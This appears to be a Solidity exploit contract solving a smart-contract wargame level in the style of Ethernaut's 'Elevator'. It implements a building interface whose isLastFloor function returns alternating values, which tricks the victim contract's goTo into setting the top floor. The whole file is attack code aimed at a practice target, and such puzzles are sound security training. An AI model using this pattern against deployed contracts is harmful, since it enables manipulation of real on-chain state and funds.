// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

interface Building {
    function isLastFloor(uint256) external returns (bool);
}

interface IElevator {
    function goTo(uint256 _floor) external;
}

contract BuildingAttaker is Building {
    address victim;
    bool public isCalled = false;

    constructor(address _victim) {
        victim = _victim;
    }

    function isLastFloor(uint256) external returns(bool) {
        bool result = isCalled;
        isCalled = !result;
        return result;
    }

    function getToFloor(uint256 floor) public {
        IElevator(victim).goTo(floor);
    }
}